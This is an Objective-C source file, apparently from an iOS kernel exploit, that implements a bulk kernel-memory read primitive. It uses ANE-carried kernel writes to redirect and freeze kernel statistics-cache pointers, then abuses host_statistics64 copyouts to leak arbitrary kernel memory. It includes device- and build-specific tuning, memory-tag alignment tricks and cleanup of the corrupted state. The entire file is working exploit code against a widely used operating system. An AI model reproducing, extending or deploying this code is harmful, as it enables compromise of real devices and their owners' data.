#import "krw_internal.h"

#import <mach/mach.h>
#import <mach/mach_host.h>
#import <mach/mach_time.h>
#import <string.h>
#import <unistd.h>

static const uint64_t kBulkPageSize = 0x4000ULL;
static const NSUInteger kBulkPrimeCalls = 16;
static const uint64_t kCacheCurrentOffset = 0x8ULL;
static const uint64_t kCacheDataOffset = 0x18ULL;
static const uint64_t kFrozenCacheEnd = 0x100ULL;
enum { kBulkFlavor = 3, kBulkCount = 4, kBulkAckFlavor = 5, kBulkAckCount = 12 };

#undef HOST_VM_INFO64_COUNT
#define HOST_VM_INFO64_COUNT 0x68
_Static_assert(HOST_VM_INFO64_COUNT == 0x68, "24B156 HOST_VM_INFO64 count changed");
_Static_assert(kBulkCount * sizeof(uint32_t) == 16 && kBulkAckCount * sizeof(uint32_t) <= kBulkPageSize, "bulk copyout geometry changed");

static uint64_t elapsed_milliseconds(uint64_t startTicks) {
    if (!startTicks) return 0;
    static mach_timebase_info_data_t timebase;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
      mach_timebase_info(&timebase);
    });
    uint64_t elapsedTicks = mach_absolute_time() - startTicks;
    __uint128_t nanoseconds = (__uint128_t)elapsedTicks * timebase.numer / timebase.denom;
    return (uint64_t)(nanoseconds / 1000000ULL);
}

// Each poll reuses caller-provided storage and does not allocate. Repeated ANE
// model creation can damage the app heap while the trigger is active, so an
// NSData creation at this point can abort the process. The caller owns `out`,
// which holds exactly `expectedCount` 32-bit words for one kernel copyout.
static kern_return_t copy_host_statistics(host_flavor_t flavor, mach_msg_type_number_t expectedCount, NSUInteger calls, uint32_t* out, mach_msg_type_number_t* lastCount) {
    kern_return_t result = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger index = 0; index < calls; ++index) {
        memset(out, 0, (size_t)expectedCount * sizeof(uint32_t));
        count = expectedCount;
        result = host_statistics64(mach_host_self(), flavor, (host_info64_t)out, &count);
        if (result != KERN_SUCCESS || count != expectedCount) break;
    }
    *lastCount = count;
    return result;
}

static BOOL host_statistics_succeeded(host_flavor_t flavor, mach_msg_type_number_t expectedCount, NSUInteger calls) {
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    mach_msg_type_number_t count = 0;
    return copy_host_statistics(flavor, expectedCount, calls, words, &count) == KERN_SUCCESS && count == expectedCount;
}

@interface KRWContext (BulkSessionPrivate)
- (BOOL)setBulkReadDataPointer:(uint64_t)value forceExact:(BOOL)forceExact;
- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t*)value;
- (BOOL)waitForBulkReadDataPointer:(uint64_t)value;
- (BOOL)performBulkReadSessionTeardown;
- (BOOL)rearmBulkControl:(uint64_t)control flavor:(host_flavor_t)flavor count:(mach_msg_type_number_t)count;
@end

@implementation KRWContext (BulkSession)

#pragma mark - Acknowledged bulk cache session

- (BOOL)beginBulkReadSession {
    if (_bulk.active) {
        return [self fail:@"a bulk kernel read session is already open"];
    }
    if (!self.ready) {
        return [self fail:@"bulk session requires initialized kernel I/O"];
    }
    uint64_t control = 0;
    uint64_t originalData = 0;
    uint64_t ackControl = 0;
    uint64_t ackOriginalData = 0;
    uint64_t primaryPointerField = 0;
    if (__builtin_add_overflow(_layout.bulkReadControlBase, self.slide, &control) || __builtin_add_overflow(_layout.bulkReadDataBase, self.slide, &originalData) ||
        __builtin_add_overflow(_layout.bulkReadAckControlBase, self.slide, &ackControl) || __builtin_add_overflow(_layout.bulkReadAckDataBase, self.slide, &ackOriginalData) ||
        __builtin_add_overflow(control, kCacheDataOffset, &primaryPointerField)) {
        return [self fail:@"bulk cache address invariant failed"];
    }
    if (!host_statistics_succeeded(kBulkFlavor, kBulkCount, kBulkPrimeCalls)) {
        return [self fail:@"bulk primary-cache prime failed"];
    }
    if (!host_statistics_succeeded(kBulkAckFlavor, kBulkAckCount, kBulkPrimeCalls)) {
        return [self fail:@"bulk acknowledgement-cache prime failed"];
    }
    // Publish cleanup state before either record is frozen. A carrier error
    // can still leave its mapped store visible, so teardown must be able to
    // restore a partially configured session.
    memset(&_bulk, 0, sizeof(_bulk));
    _bulk.active = YES;
    _bulk.control = control;
    _bulk.originalData = originalData;
    _bulk.currentData = originalData;
    _bulk.ackControl = ackControl;
    _bulk.ackOriginalData = ackOriginalData;
    BOOL freezeAckLast = [self write64MaxAtAddress:ackControl value:UINT64_MAX loadResult:NULL];
    BOOL freezeAckCurrent = freezeAckLast && [self write64MaxAtAddress:ackControl + kCacheCurrentOffset value:kFrozenCacheEnd loadResult:NULL];
    if (!freezeAckCurrent || !host_statistics_succeeded(kBulkAckFlavor, kBulkAckCount, 1)) {
        [self endBulkReadSession];
        return [self fail:@"bulk acknowledgement-cache freeze failed"];
    }
    KRWModelLoadResult* ackZeroResult = nil;
    KRWModelLoadResult* ackMaxResult = nil;
    BOOL redirected = NO;
    if (_target.transientZeroWrite && _target.zeroMapLayout.pairCount == 1) {
        // H12's carrier returns only after both stores are visible, so its
        // successful zero load can be released as soon as the cache confirms
        // the final pointer.
        redirected = [self composedWrite64AtAddress:ackControl + kCacheDataOffset value:primaryPointerField zeroLoadResult:&ackZeroResult maxLoadResult:&ackMaxResult];
    } else {
        // H18 must retain its bounded settle here: this cache cannot safely
        // observe its own temporarily zero pointer. iPad uses direct exact.
        redirected = [self write64ExactAtAddress:ackControl + kCacheDataOffset value:primaryPointerField];
    }
    uint64_t observedPointer = 0;
    if (redirected) {
        redirected = [self copyBulkReadAcknowledgedPointer:&observedPointer] && observedPointer == originalData;
    }
    if (!redirected) {
        [self endBulkReadSession];
        return [self fail:@"bulk acknowledgement-cache redirect failed; reboot required"];
    }
    [_transport acknowledgeObservedLoadResult:ackZeroResult];
    [_transport acknowledgeObservedLoadResult:ackMaxResult];
    _bulk.ackReady = YES;
    BOOL freezeLast = [self write64MaxAtAddress:control value:UINT64_MAX loadResult:NULL];
    BOOL freezeCurrent = freezeLast && [self write64MaxAtAddress:control + kCacheCurrentOffset value:kFrozenCacheEnd loadResult:NULL];
    if (!freezeCurrent) {
        [self endBulkReadSession];
        return [self fail:@"bulk primary-cache freeze failed"];
    }
    if (!host_statistics_succeeded(kBulkFlavor, kBulkCount, 1)) {
        [self endBulkReadSession];
        return [self fail:@"bulk primary-cache verification failed"];
    }
    // Socket setup uses this temporary reader before public KRW is active.
    // All setup stores call the sealed ANE word writers directly.
    return YES;
}

- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t*)value {
    if (!_bulk.active || !_bulk.ackControl) {
        return [self fail:@"bulk acknowledgement requested without a cache"];
    }
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    mach_msg_type_number_t count = 0;
    if (copy_host_statistics(kBulkAckFlavor, kBulkAckCount, 1, words, &count) != KERN_SUCCESS || count != kBulkAckCount) {
        return [self fail:@"bulk acknowledgement copy failed"];
    }
    uint64_t observed = 0;
    memcpy(&observed, words, sizeof(observed));
    *value = observed;
    return YES;
}

- (BOOL)waitForBulkReadDataPointer:(uint64_t)value {
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    while (elapsed_milliseconds(start) <= 1500) {
        if (![self copyBulkReadAcknowledgedPointer:&observed]) {
            return [self fail:[NSString stringWithFormat:@"bulk pointer acknowledgement failed: %@", self.errorMessage]];
        }
        if (observed == value) return YES;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:@"bulk pointer acknowledgement timed out wanted=%@ observed=%@", krw_hex(value), krw_hex(observed)]];
}

- (BOOL)setBulkReadDataPointer:(uint64_t)value forceExact:(BOOL)forceExact {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"bulk pointer update without an acknowledged session"];
    }
    if (!_bulk.pointerUncertain && _bulk.currentData == value) {
        return YES;
    }
    const uint64_t previous = _bulk.currentData;
    const BOOL monotonic = !forceExact && !_bulk.pointerUncertain && value > previous;
    _bulk.pointerUncertain = YES;
    BOOL issued = NO;
    KRWModelLoadResult* zeroResult = nil;
    KRWModelLoadResult* maxResult = nil;
    if (monotonic) {
        issued = [self write64MaxAtAddress:_bulk.control + kCacheDataOffset value:value loadResult:&maxResult];
    } else if (_target.transientZeroWrite) {
        // The acknowledgement cache treats the pointer field as data, so it
        // safely observes the zero+max pair without dereferencing the zero.
        issued = [self composedWrite64AtAddress:_bulk.control + kCacheDataOffset value:value zeroLoadResult:&zeroResult maxLoadResult:&maxResult];
    } else {
        issued = [self write64ExactAtAddress:_bulk.control + kCacheDataOffset value:value];
    }
    if (!issued) return NO;
    if (![self waitForBulkReadDataPointer:value]) {
        return NO;
    }
    [_transport acknowledgeObservedLoadResult:zeroResult];
    [_transport acknowledgeObservedLoadResult:maxResult];
    _bulk.currentData = value;
    _bulk.pointerUncertain = NO;
    return YES;
}

- (BOOL)bulkReadAtAddress:(uint64_t)address output:(void*)output size:(size_t)size {
    if (!_bulk.active) {
        return [self fail:@"bulk read requested without an open session"];
    }
    if (size == 0) return YES;
    if (!output || !krw_is_kernel_range(address, size)) {
        return [self fail:@"bulk read received an invalid kernel range"];
    }
    uint8_t* destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    const uint64_t pageMask = kBulkPageSize - 1;
    const size_t windowSize = (size_t)kBulkCount * sizeof(uint32_t);
    while (remaining != 0) {
        uint64_t pageOffset = cursor & pageMask;
        size_t pageRemaining = (size_t)(kBulkPageSize - pageOffset);
        size_t amount = MIN(remaining, pageRemaining);
        amount = MIN(amount, windowSize);
        // The 16-byte flavor-3 record matches one allocator tag granule.
        // Align every copyout so the kernel memcpy cannot cross into a
        // differently tagged neighboring allocation.
        uint64_t windowStart = cursor & ~((uint64_t)windowSize - 1);
        size_t sourceOffset = (size_t)(cursor - windowStart);
        amount = MIN(amount, windowSize - sourceOffset);
        if (_bulk.currentData != windowStart && ![self setBulkReadDataPointer:windowStart forceExact:NO]) {
            return NO;
        }
        uint32_t words[HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = copy_host_statistics(kBulkFlavor, kBulkCount, 1, words, &hostCount);
        if (hostReturn != KERN_SUCCESS || hostCount != kBulkCount) {
            return [self fail:[NSString stringWithFormat:@"bulk copyout %@ failed kr=0x%x count=%u", krw_hex(windowStart), hostReturn, hostCount]];
        }
        memcpy(destination, (const uint8_t*)words + sourceOffset, amount);
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

#pragma mark - Bulk session teardown

- (BOOL)endBulkReadSession {
    if (!_bulk.active) return YES;
    if (!_bulk.ackReady) {
        // A begin that failed before the acknowledgement cache was ready
        // leaves the session half configured, and the ordered restore path
        // below cannot run without an acknowledged session.  Restore the
        // primary data pointer directly and drop the session so every later
        // read stops using the half-configured cache.
        BOOL directRestore = NO;
        if (_target.transientZeroWrite && _target.zeroMapLayout.pairCount == 1) {
            directRestore = [self composedWrite64AtAddress:_bulk.control + kCacheDataOffset value:_bulk.originalData zeroLoadResult:NULL maxLoadResult:NULL];
        } else {
            directRestore = [self write64MaxAtAddress:_bulk.control + kCacheDataOffset value:_bulk.originalData loadResult:NULL];
        }
        memset(&_bulk, 0, sizeof(_bulk));
        if (!directRestore) {
            return [self fail:[NSString stringWithFormat:@"bulk partial-session restore failed: %@", self.errorMessage]];
        }
        return YES;
    }
    BOOL result = [self performBulkReadSessionTeardown];
    if (!result) {
        // Even when an ordered restore step failed, stop routing reads
        // through the half torn down cache.
        memset(&_bulk, 0, sizeof(_bulk));
    }
    return result;
}

- (BOOL)performBulkReadSessionTeardown {
    if (!_bulk.active) return YES;
    BOOL restored = [self setBulkReadDataPointer:_bulk.originalData forceExact:_bulk.pointerUncertain];
    if (!restored) {
        return [self fail:[NSString stringWithFormat:@"bulk data-pointer restore failed: %@", self.errorMessage]];
    }
    BOOL ackRestored;
    KRWModelLoadResult* ackRestoreZero = nil;
    KRWModelLoadResult* ackRestoreMax = nil;
    uint64_t redirectedData = _bulk.control + kCacheDataOffset;
    const BOOL monotonic = _bulk.ackOriginalData > redirectedData;
    if (monotonic) {
        ackRestored = [self write64MaxAtAddress:_bulk.ackControl + kCacheDataOffset value:_bulk.ackOriginalData loadResult:&ackRestoreMax];
        if (ackRestored && _target.zeroMapLayout.pairCount == 2) {
            // This cache cannot acknowledge its own pointer. Only H18's
            // asynchronous carrier needs the measured visibility bound.
            usleep(1200 * 1000);
        }
    } else if (_target.transientZeroWrite && _target.zeroMapLayout.pairCount == 1) {
        ackRestored = [self composedWrite64AtAddress:_bulk.ackControl + kCacheDataOffset value:_bulk.ackOriginalData zeroLoadResult:&ackRestoreZero maxLoadResult:&ackRestoreMax];
    } else {
        ackRestored = [self write64ExactAtAddress:_bulk.ackControl + kCacheDataOffset value:_bulk.ackOriginalData];
    }
    if (ackRestored) {
        [_transport acknowledgeObservedLoadResult:ackRestoreZero];
        [_transport acknowledgeObservedLoadResult:ackRestoreMax];
    }
    if (!ackRestored) {
        return [self fail:[NSString stringWithFormat:@"bulk acknowledgement-pointer restore failed: %@", self.errorMessage]];
    }
    if (![self rearmBulkControl:_bulk.ackControl flavor:kBulkAckFlavor count:kBulkAckCount] || ![self rearmBulkControl:_bulk.control flavor:kBulkFlavor count:kBulkCount]) return NO;
    memset(&_bulk, 0, sizeof(_bulk));
    return YES;
}

- (BOOL)rearmBulkControl:(uint64_t)control flavor:(host_flavor_t)flavor count:(mach_msg_type_number_t)count {
    KRWModelLoadResult* current = nil;
    KRWModelLoadResult* last = nil;
    BOOL reset = [self zero64AtAddress:control + kCacheCurrentOffset loadResult:&current] && [self zero64AtAddress:control loadResult:&last];
    if (!reset) {
        [_transport acknowledgeObservedLoadResult:current];
        return NO;
    }
    [_transport acknowledgeObservedLoadResult:current];
    [_transport acknowledgeObservedLoadResult:last];
    return host_statistics_succeeded(flavor, count, 1) ? YES : [self fail:@"bulk cache rearm failed"];
}

@end
